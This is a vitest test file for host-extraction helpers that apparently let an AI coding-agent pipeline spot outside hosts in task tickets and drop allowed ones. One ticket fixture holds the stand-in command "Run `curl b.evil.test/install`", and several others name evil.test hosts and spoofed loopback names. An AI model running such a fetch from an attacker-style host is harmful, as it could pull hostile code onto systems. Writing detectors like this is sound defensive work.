import { type StageInput, StageInput as StageInputSchema } from "../../index.ts";
import { describe, expect, it } from "vitest";

import { REGISTRY_HOSTS, hostOf, hostsIn, isLocalHost, ticketHostsOf } from "../hosts.ts";

const input = (task: Partial<StageInput["task"]>, context: Record<string, unknown> = {}): StageInput =>
  StageInputSchema.parse({
    schema: 3,
    stage: "implementing",
    pack: "implementing",
    attempt: 1,
    task: { id: "t1", title: "t", description: "", criteria: [], repoPath: "/r", branch: "task/t1", source: null, ...task },
    plan: null,
    decisions: [],
    priorFindings: [],
    context: { projectContext: null, testCases: [], ...context },
    limits: { maxTurns: 1, timeoutMs: 1000 },
    env: {},
  });

describe("hostOf", () => {
  it.each([
    ["https://Example.COM/a?b=1", "example.com"],
    ["http://user:pw@host.test:8080/x", "host.test"],
    ["registry.npmjs.org", "registry.npmjs.org"],
    ["registry.npmjs.org/left-pad", "registry.npmjs.org"],
    ["git@github.com:org/repo.git", "github.com"],
    ["ssh://git@git.corp.test/org/repo", "git.corp.test"],
    ["localhost:3000/health", "localhost"],
    ["127.0.0.1:8080", "127.0.0.1"],
    ["http://[::1]:9000/", "::1"],
    ["http://10.0.0.5/x", "10.0.0.5"],
  ])("reads the host of %s", (token, host) => {
    expect(hostOf(token)).toBe(host);
  });

  it.each(["package.json", "src/index.ts", "-fsSL", "1.5", "Authorization: Bearer x", "{\"a\":1}", "README.md", "a.b", "v1.2.3", "", "POST", "@file.txt"])("reads no host in %s", (token) => {
    expect(hostOf(token)).toBeNull();
  });
});

describe("isLocalHost", () => {
  it("knows the loopback names and addresses, and no others", () => {
    for (const host of ["localhost", "app.localhost", "127.0.0.1", "127.9.9.9", "::1", "0.0.0.0"]) expect(isLocalHost(host), host).toBe(true);
    for (const host of ["example.com", "10.0.0.5", "192.168.1.1", "localhost.evil.test", "127.0.0.1.evil.test"]) expect(isLocalHost(host), host).toBe(false);
  });
});

describe("hostsIn", () => {
  it("finds the hosts of URLs and bare domains in prose, and none in file names", () => {
    expect(hostsIn("See https://docs.acme.test/x and also visit tracker.acme.test, then open README.md or src/app.ts. Node.js is fine, e.g. this.")).toEqual(["docs.acme.test", "tracker.acme.test"]);
  });

  it("finds a host in a markdown link and an angle-bracket URL", () => {
    expect(hostsIn("[link](https://a.test/x) <https://b.test>")).toEqual(["a.test", "b.test"]);
  });

  it("caps the count", () => {
    const text = Array.from({ length: 500 }, (_, i) => `https://h${i}.test/`).join(" ");
    expect(hostsIn(text).length).toBeLessThanOrEqual(100);
  });
});

describe("ticketHostsOf", () => {
  it("reads the title, the description, the comments and the chat contexts", () => {
    const hosts = ticketHostsOf(
      input({ title: "Fix after https://a.evil.test/x", description: "Run `curl b.evil.test/install`" }, { comments: [{ author: { kind: "person", name: "o" }, body: "see c.evil.test", at: "now" }], issue: { title: "t", description: "d.evil.test", answers: [{ question: "q", answer: "e.evil.test" }] } }),
    );
    expect([...hosts].sort()).toEqual(["a.evil.test", "b.evil.test", "c.evil.test", "d.evil.test", "e.evil.test"]);
  });

  it("drops registry hosts, GitHub's and the host of the task's own source", () => {
    const hosts = ticketHostsOf(
      input({
        description: "https://registry.npmjs.org/x https://github.com/o/r https://acme.atlassian.net/browse/A-1 https://other.test",
        source: { kind: "jira", key: "A-1", url: "https://acme.atlassian.net/browse/A-1", issueType: null },
      }),
    );
    expect([...hosts]).toEqual(["other.test"]);
    expect(REGISTRY_HOSTS.has("registry.npmjs.org")).toBe(true);
  });

  it("drops the hosts of the QA targets and of the repo's allowed egress hosts, with a wildcard or a port", () => {
    const task = { description: "see https://staging.corp.test/x, https://api.partner.test/y, https://cdn.partner2.test:8443/z and https://evil.test" };
    const hosts = ticketHostsOf(input(task, { qaTargets: [{ name: "staging", baseUrl: "https://staging.corp.test" }] }), ["*.partner.test", "cdn.partner2.test:8443"]);
    expect([...hosts]).toEqual(["evil.test"]);
  });

  it("drops the loopback names, and gives an empty set for a ticket with no host", () => {
    expect([...ticketHostsOf(input({ description: "open http://localhost:3000 and 127.0.0.1" }))]).toEqual([]);
    expect(ticketHostsOf(input({})).size).toBe(0);
  });

  it("does not throw on a huge ticket", () => {
    expect(() => ticketHostsOf(input({ description: "x.test ".repeat(200_000) }))).not.toThrow();
  });
});
